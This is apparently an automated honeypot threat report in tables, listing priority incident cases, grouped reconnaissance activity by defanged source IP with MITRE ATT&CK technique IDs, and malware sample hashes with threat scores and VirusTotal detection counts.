| IR-63d62c5ceb62 | HIGH | `160.119.66[.]206` | 2026-11-29 10:00 | Y | 6 | 0 | `T1059.004 · T1078 · T1105` |
| IR-4793009266ce | HIGH | `163.52.135[.]28` | 2026-11-29 10:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-b06955827ed9 | HIGH | `177.75.235[.]46` | 2026-11-29 10:02 | Y | 1 | 0 | `T1078 · T1592` |
| IR-2207576aab49 | HIGH | `199.165.159[.]73` | 2026-11-29 10:05 | Y | 3 | 0 | `T1078` |
| IR-7e748eba0987 | HIGH | `193.32.162[.]84` | 2026-11-29 10:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-343da80e8495 | HIGH | `77.90.185[.]29` | 2026-11-29 10:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2d3f591e6e60 | HIGH | `138.226.239[.]234` | 2026-11-29 10:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-10af255c9274 | HIGH | `193.32.162[.]84` | 2026-11-29 10:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2d13e1b69af3 | HIGH | `193.32.162[.]84` | 2026-11-29 10:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c86d59000a26 | HIGH | `161.49.89[.]39` | 2026-11-29 10:12 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-939e467b074d | HIGH | `161.49.89[.]39` | 2026-11-29 10:12 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c29c0ef08fd1 | HIGH | `218.23.192[.]91` | 2026-11-29 10:12 | Y | 20 | 1 | `T1021.004 · T1053.003 · T1057` |
| IR-144af4d011e5 | HIGH | `193.32.162[.]84` | 2026-11-29 10:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b3928175b373 | HIGH | `193.32.162[.]84` | 2026-11-29 10:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b402a3982754 | HIGH | `193.32.162[.]84` | 2026-11-29 10:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e4e97c1626cb | HIGH | `193.32.162[.]84` | 2026-11-29 10:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ed175fde702b | HIGH | `193.32.162[.]84` | 2026-11-29 10:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7388e7381b5b | HIGH | `193.32.162[.]84` | 2026-11-29 10:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-00bfdd4013cd | HIGH | `193.32.162[.]84` | 2026-11-29 10:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cd0b6f29e4cc | HIGH | `193.32.162[.]84` | 2026-11-29 10:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
_… 253 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `139.19.117[.]129` | **4** | 2026-11-29 05:36 | 2026-11-29 10:34 | 0m | 8 | `T1110.001 · T1592` | 🟢 LOW |
| `139.19.117[.]129` | **4** | 2026-11-29 13:32 | 2026-11-29 18:30 | 0m | 8 | `T1110.001 · T1592` | 🟢 LOW |
| `188.166.223[.]22` | **4** | 2026-11-29 13:02 | 2026-11-29 18:01 | 3m | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]78` | **3** | 2026-11-29 05:43 | 2026-11-29 08:10 | 0m | 3 | `T1110.001` | 🟢 LOW |
| `39.152.176[.]56` | **3** | 2026-11-29 12:48 | 2026-11-29 16:04 | 1m | 0 | `T1592` | 🟢 LOW |
| `137.184.5[.]188` | **2** | 2026-11-29 03:32 | 2026-11-29 04:38 | 1m | 0 | `T1592` | 🟢 LOW |
| `163.52.135[.]28` | **2** | 2026-11-29 07:13 | 2026-11-29 08:03 | 4m | 0 | `T1592` | 🟢 LOW |
| `188.166.223[.]22` | **2** | 2026-11-29 06:43 | 2026-11-29 08:02 | 1m | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]78` | **2** | 2026-11-29 13:37 | 2026-11-29 14:27 | 0m | 2 | `T1110.001` | 🟢 LOW |
| `195.178.110[.]78` | **2** | 2026-11-29 17:19 | 2026-11-29 18:03 | 0m | 2 | `T1110.001 · T1592` | 🟢 LOW |
| `31.220.0[.]26` | **2** | 2026-11-29 15:55 | 2026-11-29 17:53 | 1m | 0 | `T1592` | 🟢 LOW |
| `101.47.8[.]113` | 1 | 2026-11-29 03:02 | 2026-11-29 03:02 | 1s | 0 | `T1592` | 🟢 LOW |
| `103.104.234[.]13` | 1 | 2026-11-29 15:30 | 2026-11-29 15:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.172.236[.]241` | 1 | 2026-11-29 03:38 | 2026-11-29 03:38 | 1s | 0 | `T1592` | 🟢 LOW |
| `103.48.192[.]48` | 1 | 2026-11-29 07:45 | 2026-11-29 07:46 | 1s | 0 | `T1592` | 🟢 LOW |
| `103.94.131[.]100` | 1 | 2026-11-29 10:55 | 2026-11-29 10:55 | 1s | 0 | `T1592` | 🟢 LOW |
| `104.248.201[.]187` | 1 | 2026-11-29 13:13 | 2026-11-29 13:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `109.160.32[.]162` | 1 | 2026-11-29 09:07 | 2026-11-29 09:08 | 8s | 0 | `T1592` | 🟢 LOW |
| `109.7.242[.]36` | 1 | 2026-11-29 10:58 | 2026-11-29 10:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `112.219.151[.]50` | 1 | 2026-11-29 13:51 | 2026-11-29 13:51 | 1s | 0 | `T1592` | 🟢 LOW |
| `115.23.48[.]47` | 1 | 2026-11-29 14:24 | 2026-11-29 14:24 | 12s | 0 | `T1592` | 🟢 LOW |
| `116.123.150[.]231` | 1 | 2026-11-29 04:27 | 2026-11-29 04:28 | 1s | 0 | `T1592` | 🟢 LOW |
| `116.206.192[.]155` | 1 | 2026-11-29 06:18 | 2026-11-29 06:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `120.26.12[.]6` | 1 | 2026-11-29 11:43 | 2026-11-29 11:43 | 4s | 0 | `T1592` | 🟢 LOW |
| `120.26.83[.]180` | 1 | 2026-11-29 18:12 | 2026-11-29 18:12 | 1s | 0 | `T1592` | 🟢 LOW |
| `121.152.123[.]106` | 1 | 2026-11-29 15:07 | 2026-11-29 15:08 | 18s | 0 | `T1592` | 🟢 LOW |
| `131.161.249[.]165` | 1 | 2026-11-29 04:53 | 2026-11-29 04:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `133.88.99[.]250` | 1 | 2026-11-29 11:31 | 2026-11-29 11:31 | 1s | 0 | `T1592` | 🟢 LOW |
| `137.184.102[.]147` | 1 | 2026-11-29 18:51 | 2026-11-29 18:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `137.184.5[.]188` | 1 | 2026-11-29 08:37 | 2026-11-29 08:38 | 49s | 0 | `T1592` | 🟢 LOW |
| `137.184.5[.]188` | 1 | 2026-11-29 12:52 | 2026-11-29 12:54 | 120s | 0 | `T1592` | 🟢 LOW |
| `137.184.5[.]188` | 1 | 2026-11-29 15:54 | 2026-11-29 15:55 | 37s | 0 | `T1592` | 🟢 LOW |
| `138.249.7[.]155` | 1 | 2026-11-29 13:08 | 2026-11-29 13:08 | 1s | 0 | `T1592` | 🟢 LOW |
| `14.57.186[.]60` | 1 | 2026-11-29 09:54 | 2026-11-29 09:55 | 18s | 0 | `T1592` | 🟢 LOW |
| `152.32.208[.]73` | 1 | 2026-11-29 17:26 | 2026-11-29 17:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `153.232.117[.]86` | 1 | 2026-11-29 08:28 | 2026-11-29 08:28 | 13s | 0 | `T1592` | 🟢 LOW |
| `154.51.59[.]118` | 1 | 2026-11-29 04:28 | 2026-11-29 04:28 | 1s | 0 | `T1592` | 🟢 LOW |
| `160.251.202[.]248` | 1 | 2026-11-29 17:01 | 2026-11-29 17:01 | 1s | 0 | `T1592` | 🟢 LOW |
| `161.49.89[.]39` | 1 | 2026-11-29 10:12 | 2026-11-29 10:12 | 1s | 0 | `T1592` | 🟢 LOW |
| `165.227.188[.]97` | 1 | 2026-11-29 05:57 | 2026-11-29 05:57 | 8s | 0 | `T1592` | 🟢 LOW |
| `166.62.41[.]96` | 1 | 2026-11-29 08:55 | 2026-11-29 08:56 | 48s | 0 | `T1592` | 🟢 LOW |
| `172.104.11[.]34` | 1 | 2026-11-29 09:29 | 2026-11-29 09:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `175.206.251[.]46` | 1 | 2026-11-29 14:39 | 2026-11-29 14:39 | 20s | 0 | `T1592` | 🟢 LOW |
| `18.116.101[.]220` | 1 | 2026-11-29 05:30 | 2026-11-29 05:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.218.118[.]203` | 1 | 2026-11-29 07:45 | 2026-11-29 07:45 | 9s | 0 | `T1592` | 🟢 LOW |
| `183.109.238[.]204` | 1 | 2026-11-29 03:16 | 2026-11-29 03:16 | 26s | 0 | `T1592` | 🟢 LOW |
| `184.105.139[.]69` | 1 | 2026-11-29 12:08 | 2026-11-29 12:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.225.41[.]192` | 1 | 2026-11-29 16:42 | 2026-11-29 16:42 | 3s | 0 | `T1592` | 🟢 LOW |
| `186.139.222[.]37` | 1 | 2026-11-29 07:14 | 2026-11-29 07:14 | 13s | 0 | `T1592` | 🟢 LOW |
| `188.166.223[.]22` | 1 | 2026-11-29 10:13 | 2026-11-29 10:14 | 63s | 0 | `T1592` | 🟢 LOW |
| `193.32.162[.]84` | 1 | 2026-11-29 10:18 | 2026-11-29 10:18 | 5s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `193.47.62[.]147` | 1 | 2026-11-29 18:48 | 2026-11-29 18:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `194.164.107[.]6` | 1 | 2026-11-29 05:21 | 2026-11-29 05:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]217` | 1 | 2026-11-29 13:19 | 2026-11-29 13:19 | 4s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `195.178.110[.]78` | 1 | 2026-11-29 03:26 | 2026-11-29 03:26 | 1s | 1 | `T1110.001` | 🟢 LOW |
| `195.96.139[.]124` | 1 | 2026-11-29 06:37 | 2026-11-29 06:37 | 1s | 0 | `T1592` | 🟢 LOW |
| `195.96.139[.]167` | 1 | 2026-11-29 09:05 | 2026-11-29 09:05 | 1s | 0 | `T1592` | 🟢 LOW |
| `20.127.171[.]162` | 1 | 2026-11-29 18:04 | 2026-11-29 18:05 | 10s | 0 | `T1592` | 🟢 LOW |
| `20.171.13[.]9` | 1 | 2026-11-29 05:12 | 2026-11-29 05:12 | 9s | 0 | `T1592` | 🟢 LOW |
| `20.225.107[.]116` | 1 | 2026-11-29 09:54 | 2026-11-29 09:54 | 13s | 0 | `T1592` | 🟢 LOW |
| `200.138.46[.]242` | 1 | 2026-11-29 05:10 | 2026-11-29 05:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `200.174.115[.]18` | 1 | 2026-11-29 02:57 | 2026-11-29 02:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `209.99.190[.]215` | 1 | 2026-11-29 16:19 | 2026-11-29 16:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `211.193.149[.]175` | 1 | 2026-11-29 06:53 | 2026-11-29 06:53 | 18s | 0 | `T1592` | 🟢 LOW |
| `213.230.87[.]4` | 1 | 2026-11-29 05:23 | 2026-11-29 05:24 | 13s | 0 | `T1592` | 🟢 LOW |
| `216.226.77[.]123` | 1 | 2026-11-29 07:30 | 2026-11-29 07:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.226.78[.]120` | 1 | 2026-11-29 07:03 | 2026-11-29 07:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `220.121.165[.]165` | 1 | 2026-11-29 07:19 | 2026-11-29 07:20 | 30s | 0 | `T1592` | 🟢 LOW |
| `221.156.173[.]44` | 1 | 2026-11-29 16:18 | 2026-11-29 16:19 | 29s | 0 | `T1592` | 🟢 LOW |
| `221.166.164[.]167` | 1 | 2026-11-29 10:55 | 2026-11-29 10:56 | 19s | 0 | `T1592` | 🟢 LOW |
| `35.206.140[.]3` | 1 | 2026-11-29 03:36 | 2026-11-29 03:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.153[.]174` | 1 | 2026-11-29 05:17 | 2026-11-29 05:17 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.206.163[.]40` | 1 | 2026-11-29 03:57 | 2026-11-29 03:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.152[.]25` | 1 | 2026-11-29 03:25 | 2026-11-29 03:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.44[.]168` | 1 | 2026-11-29 05:19 | 2026-11-29 05:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `36.37.73[.]242` | 1 | 2026-11-29 03:57 | 2026-11-29 03:57 | 1s | 0 | `T1592` | 🟢 LOW |
| `39.152.176[.]56` | 1 | 2026-11-29 18:04 | 2026-11-29 18:04 | 18s | 0 | `T1592` | 🟢 LOW |
| `4.249.17[.]209` | 1 | 2026-11-29 14:09 | 2026-11-29 14:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `40.117.97[.]0` | 1 | 2026-11-29 04:46 | 2026-11-29 04:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `40.74.208[.]34` | 1 | 2026-11-29 12:56 | 2026-11-29 12:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `41.204.63[.]118` | 1 | 2026-11-29 04:02 | 2026-11-29 04:02 | 1s | 0 | `T1592` | 🟢 LOW |
| `43.103.45[.]150` | 1 | 2026-11-29 10:39 | 2026-11-29 10:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.103.47[.]152` | 1 | 2026-11-29 17:24 | 2026-11-29 17:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.129.56[.]70` | 1 | 2026-11-29 08:46 | 2026-11-29 08:46 | 2s | 0 | `T1592` | 🟢 LOW |
| `43.99.56[.]28` | 1 | 2026-11-29 02:59 | 2026-11-29 02:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-11-29 03:11 | 2026-11-29 03:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.80[.]243` | 1 | 2026-11-29 13:09 | 2026-11-29 13:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `47.236.165[.]237` | 1 | 2026-11-29 14:27 | 2026-11-29 14:27 | 36s | 0 | `T1592` | 🟢 LOW |
| `50.6.194[.]35` | 1 | 2026-11-29 06:26 | 2026-11-29 06:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `51.75.251[.]135` | 1 | 2026-11-29 03:43 | 2026-11-29 03:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `58.177.78[.]181` | 1 | 2026-11-29 04:29 | 2026-11-29 04:30 | 30s | 0 | `T1592` | 🟢 LOW |
| `59.12.111[.]239` | 1 | 2026-11-29 17:22 | 2026-11-29 17:22 | 13s | 0 | `T1592` | 🟢 LOW |
| `60.188.249[.]64` | 1 | 2026-11-29 06:51 | 2026-11-29 06:51 | 8s | 0 | `T1592` | 🟢 LOW |
| `62.60.130[.]148` | 1 | 2026-11-29 07:02 | 2026-11-29 07:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `62.60.130[.]148` | 1 | 2026-11-29 16:05 | 2026-11-29 16:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]107` | 1 | 2026-11-29 08:05 | 2026-11-29 08:05 | 2s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]97` | 1 | 2026-11-29 13:31 | 2026-11-29 13:31 | 5s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]133` | 1 | 2026-11-29 16:26 | 2026-11-29 16:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]142` | 1 | 2026-11-29 05:55 | 2026-11-29 05:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]202` | 1 | 2026-11-29 15:32 | 2026-11-29 15:32 | 2s | 0 | `T1592` | 🟢 LOW |
| `71.6.135[.]131` | 1 | 2026-11-29 08:13 | 2026-11-29 08:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `73.110.46[.]43` | 1 | 2026-11-29 08:49 | 2026-11-29 08:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `74.162.106[.]25` | 1 | 2026-11-29 03:51 | 2026-11-29 03:51 | 1s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-11-29 12:58 | 2026-11-29 12:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-11-29 16:52 | 2026-11-29 16:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.67.26[.]186` | 1 | 2026-11-29 05:00 | 2026-11-29 05:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.75.14[.]166` | 1 | 2026-11-29 03:06 | 2026-11-29 03:08 | 120s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-11-29 14:15 | 2026-11-29 14:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-11-29 04:22 | 2026-11-29 04:22 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-11-29 08:39 | 2026-11-29 08:39 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-11-29 12:59 | 2026-11-29 12:59 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-11-29 17:09 | 2026-11-29 17:09 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.114[.]118` | 1 | 2026-11-29 12:23 | 2026-11-29 12:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.15.177[.]203` | 1 | 2026-11-29 16:35 | 2026-11-29 16:35 | 6s | 0 | `T1592` | 🟢 LOW |
| `80.249.185[.]244` | 1 | 2026-11-29 03:18 | 2026-11-29 03:18 | 13s | 0 | `T1592` | 🟢 LOW |
| `81.31.155[.]101` | 1 | 2026-11-29 05:03 | 2026-11-29 05:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `83.22.153[.]198` | 1 | 2026-11-29 09:28 | 2026-11-29 09:28 | 15s | 0 | `T1592` | 🟢 LOW |
| `84.54.70[.]110` | 1 | 2026-11-29 05:54 | 2026-11-29 05:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.198.19[.]239` | 1 | 2026-11-29 13:11 | 2026-11-29 13:11 | 2s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]28` | 1 | 2026-11-29 09:28 | 2026-11-29 09:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]41` | 1 | 2026-11-29 10:27 | 2026-11-29 10:27 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]45` | 1 | 2026-11-29 09:27 | 2026-11-29 09:27 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]53` | 1 | 2026-11-29 03:13 | 2026-11-29 03:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]8` | 1 | 2026-11-29 05:18 | 2026-11-29 05:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `88.135.202[.]171` | 1 | 2026-11-29 07:27 | 2026-11-29 07:27 | 13s | 0 | `T1592` | 🟢 LOW |
| `91.109.225[.]205` | 1 | 2026-11-29 13:15 | 2026-11-29 13:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `95.85.244[.]17` | 1 | 2026-11-29 07:15 | 2026-11-29 07:15 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (838 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |
